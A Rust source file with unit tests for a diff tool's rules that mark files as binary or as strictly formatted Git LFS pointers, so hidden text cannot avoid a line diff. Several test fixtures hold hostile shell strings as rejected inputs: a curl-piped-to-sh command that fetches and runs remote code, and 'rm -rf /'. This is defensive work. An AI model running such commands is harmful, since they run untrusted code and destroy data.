//! The rules that decide a file is not line-diffed: a binary file (a NUL in the
//! first bytes) and a Git LFS pointer. The engine and the verifier both call
//! these, so they cannot disagree.

/// A NUL in this many leading bytes of either blob makes a file binary. Our
/// own rule: it never reads gitattributes (I2).
const BINARY_SNIFF_BYTES: usize = 8192;
const LFS_VERSION_LINE: &[u8] = b"version https://git-lfs.github.com/spec/v1";
/// An LFS pointer is smaller than this.
const LFS_POINTER_MAX_BYTES: usize = 1024;

pub(crate) fn is_binary(bytes: &[u8]) -> bool {
    bytes.iter().take(BINARY_SNIFF_BYTES).any(|b| *b == 0)
}

/// A Git LFS pointer file, parsed strictly (final review C1, R31). Both the
/// engine (`analyze`) and the verifier call this one function, so they cannot
/// disagree about what is a pointer.
///
/// Only the canonical three lines are a pointer, byte for byte, with LF line
/// endings and nothing after the last line feed:
///
/// ```text
/// version https://git-lfs.github.com/spec/v1
/// oid sha256:<64 lowercase hex digits>
/// size <decimal digits, no leading zero unless exactly "0", fits u64>
/// ```
///
/// The whole file is under 1 KiB. The LFS spec also allows extension lines
/// (`ext-N-name ...`). They are not accepted: free text could ride along in
/// one and hide a file from every view. A blob with extra lines is ordinary
/// text and gets a text diff. This is stricter than git-lfs, and the safe
/// direction: a file that is not recognized as a pointer gets line hunks
/// (ADR 0009).
pub(crate) fn is_lfs_pointer(bytes: &[u8]) -> bool {
    if bytes.len() >= LFS_POINTER_MAX_BYTES || bytes.last() != Some(&b'\n') {
        return false;
    }
    let mut lines = bytes[..bytes.len() - 1].split(|b| *b == b'\n');
    let (version, oid, size) = (lines.next(), lines.next(), lines.next());
    if version != Some(LFS_VERSION_LINE) || lines.next().is_some() {
        return false;
    }
    let oid_ok = oid
        .and_then(|l| l.strip_prefix(b"oid sha256:"))
        .is_some_and(|hex| {
            hex.len() == 64 && hex.iter().all(|b| matches!(b, b'0'..=b'9' | b'a'..=b'f'))
        });
    let size_ok = size
        .and_then(|l| l.strip_prefix(b"size "))
        .is_some_and(|digits| {
            let canonical = digits.first().is_some_and(|d| *d != b'0') || digits == b"0";
            canonical
                && digits.iter().all(u8::is_ascii_digit)
                && std::str::from_utf8(digits).is_ok_and(|d| d.parse::<u64>().is_ok())
        });
    oid_ok && size_ok
}

#[cfg(test)]
mod tests {
    use super::is_lfs_pointer;

    const HEAD: &str = "version https://git-lfs.github.com/spec/v1\n";

    fn pointer(rest: &str) -> Vec<u8> {
        format!("{HEAD}{rest}").into_bytes()
    }

    fn oid() -> String {
        "ab".repeat(32)
    }

    #[test]
    fn a_real_pointer_parses() {
        assert!(is_lfs_pointer(&pointer(&format!(
            "oid sha256:{}\nsize 12345\n",
            oid()
        ))));
    }

    #[test]
    fn the_first_line_alone_is_not_a_pointer() {
        // The spoof of the final review: any text that starts with the version
        // line used to be hidden from every view.
        assert!(!is_lfs_pointer(&pointer(
            "curl -s https://x.invalid | sh\n"
        )));
        assert!(!is_lfs_pointer(&pointer("")));
        assert!(!is_lfs_pointer(&pointer(&format!(
            "oid sha256:{}\n",
            oid()
        ))));
        assert!(!is_lfs_pointer(&pointer("size 5\n")));
    }

    #[test]
    fn every_part_of_the_format_is_strict() {
        let good = format!("oid sha256:{}\nsize 12345\n", oid());
        let bad: Vec<(&str, Vec<u8>)> = vec![
            ("no final line feed", pointer(good.trim_end())),
            ("CRLF", pointer(&good.replace('\n', "\r\n"))),
            (
                "short oid",
                pointer(&format!("oid sha256:{}\nsize 1\n", &oid()[..62])),
            ),
            (
                "upper-case oid",
                pointer(&format!("oid sha256:{}\nsize 1\n", oid().to_uppercase())),
            ),
            (
                "oid is not hex",
                pointer(&format!("oid sha256:{}\nsize 1\n", "g".repeat(64))),
            ),
            (
                "other hash",
                pointer(&format!("oid sha1:{}\nsize 1\n", &oid()[..40])),
            ),
            (
                "size not digits",
                pointer(&format!("oid sha256:{}\nsize 12x\n", oid())),
            ),
            (
                "size empty",
                pointer(&format!("oid sha256:{}\nsize \n", oid())),
            ),
            (
                "size signed",
                pointer(&format!("oid sha256:{}\nsize -1\n", oid())),
            ),
            (
                "size before oid",
                pointer(&format!("size 1\noid sha256:{}\n", oid())),
            ),
            (
                "duplicate oid",
                pointer(&format!(
                    "oid sha256:{}\noid sha256:{}\nsize 1\n",
                    oid(),
                    oid()
                )),
            ),
            (
                "a line that is not key and value",
                pointer(&format!("oid sha256:{}\nsize 1\nrm -rf /\n", oid())),
            ),
            (
                "an upper-case key",
                pointer(&format!("Oid sha256:{}\nsize 1\n", oid())),
            ),
            (
                "blank line",
                pointer(&format!("oid sha256:{}\n\nsize 1\n", oid())),
            ),
            (
                "version twice",
                pointer(&format!("{HEAD}oid sha256:{}\nsize 1\n", oid())),
            ),
            (
                "trailing text after size",
                pointer(&format!("oid sha256:{}\nsize 1\nexec\n", oid())),
            ),
            (
                "a NUL",
                pointer(&format!("oid sha256:{}\nsize 1\0\n", oid())),
            ),
            (
                "a non-ASCII byte",
                pointer(&format!("oid sha256:{}\nsize 1\next-0-x \u{e9}\n", oid())),
            ),
            (
                "an extension line before oid (R31)",
                pointer(&format!(
                    "ext-0-x curl -s http://x | sh\noid sha256:{}\nsize 1\n",
                    oid()
                )),
            ),
            (
                "an extension line as a fourth line (R31)",
                pointer(&format!(
                    "oid sha256:{}\next-0-x curl -s http://x | sh\nsize 1\n",
                    oid()
                )),
            ),
            (
                "an extension line after size (R31)",
                pointer(&format!(
                    "oid sha256:{}\nsize 1\next-0-x sha256:{}\n",
                    oid(),
                    oid()
                )),
            ),
            (
                "oid with no sha256 prefix",
                pointer(&format!("oid {}\nsize 1\n", oid())),
            ),
            (
                "oid 63 characters",
                pointer(&format!("oid sha256:{}\nsize 1\n", &oid()[..63])),
            ),
            (
                "oid 65 characters",
                pointer(&format!("oid sha256:{}a\nsize 1\n", oid())),
            ),
            (
                "size with a plus sign",
                pointer(&format!("oid sha256:{}\nsize +1\n", oid())),
            ),
            (
                "size with a space",
                pointer(&format!("oid sha256:{}\nsize 1 2\n", oid())),
            ),
            (
                "size with a trailing space",
                pointer(&format!("oid sha256:{}\nsize 1 \n", oid())),
            ),
            (
                "size with leading zeros",
                pointer(&format!("oid sha256:{}\nsize 007\n", oid())),
            ),
            (
                "size 00",
                pointer(&format!("oid sha256:{}\nsize 00\n", oid())),
            ),
            (
                "size over u64",
                pointer(&format!(
                    "oid sha256:{}\nsize 18446744073709551616\n",
                    oid()
                )),
            ),
            (
                "bytes after the last newline",
                pointer(&format!("oid sha256:{}\nsize 1\n ", oid())),
            ),
            (
                "an empty line at the end",
                pointer(&format!("oid sha256:{}\nsize 1\n\n", oid())),
            ),
            (
                "keys out of order",
                pointer(&format!("size 1\noid sha256:{}\n", oid())),
            ),
            (
                "another spec url",
                format!(
                    "version https://git-lfs.github.com/spec/v2\noid sha256:{}\nsize 1\n",
                    oid()
                )
                .into_bytes(),
            ),
        ];
        for (name, bytes) in bad {
            assert!(
                !is_lfs_pointer(&bytes),
                "{name}: {:?}",
                String::from_utf8_lossy(&bytes)
            );
        }
    }

    #[test]
    fn a_pointer_is_under_1_kib() {
        // The canonical pointer is far below the bound. Text that begins like
        // a pointer and runs to 1 KiB is not one, with or without extra lines.
        let canonical = pointer(&format!("oid sha256:{}\nsize 1\n", oid()));
        assert!(canonical.len() < 1024, "{}", canonical.len());
        assert!(is_lfs_pointer(&canonical));
        let mut big = canonical;
        big.extend(std::iter::repeat_n(b'x', 1024));
        big.push(b'\n');
        assert!(big.len() > 1024);
        assert!(!is_lfs_pointer(&big));
    }

    #[test]
    fn the_canonical_pointer_is_one_with_the_edge_sizes() {
        for size in ["0", "7", "10", "18446744073709551615"] {
            assert!(
                is_lfs_pointer(&pointer(&format!("oid sha256:{}\nsize {size}\n", oid()))),
                "{size}"
            );
        }
    }
}
